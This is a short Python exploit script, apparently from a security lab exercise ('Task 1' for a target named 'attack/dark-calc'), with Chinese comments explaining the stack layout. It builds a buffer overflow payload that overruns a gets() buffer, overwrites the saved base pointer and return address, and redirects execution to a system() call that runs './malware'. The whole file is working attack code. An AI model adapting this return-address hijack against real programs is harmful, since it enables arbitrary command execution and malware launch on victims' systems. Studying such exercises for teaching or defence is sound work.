#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc"""

import struct
import sys

# input() 的栈帧：
#   rbp-0x10  expression[16]   gets() 往这里写
#   rbp+0x00  saved rbp
#   rbp+0x08  返回地址
# input() 返回前会 strcpy(command_buf, expression)，command_buf 在 .bss 的 0x6030d0，
# 所以返回地址填 0x401a6b（eval+0x94，正好是 strcpy 之后那条 mov edi,0x6030d0; call system@plt）

payload  = b"./malware\x00"                    # 10 字节，最后进 command_buf
payload += b"A" * 6                            # 补满 16 字节
payload += struct.pack("<Q", 0x721000800ff0)   # 覆盖 saved rbp，指回 main 那边，返回时可以正常退出
payload += struct.pack("<Q", 0x401a6b)         # 返回地址

sys.stdout.buffer.write(payload)
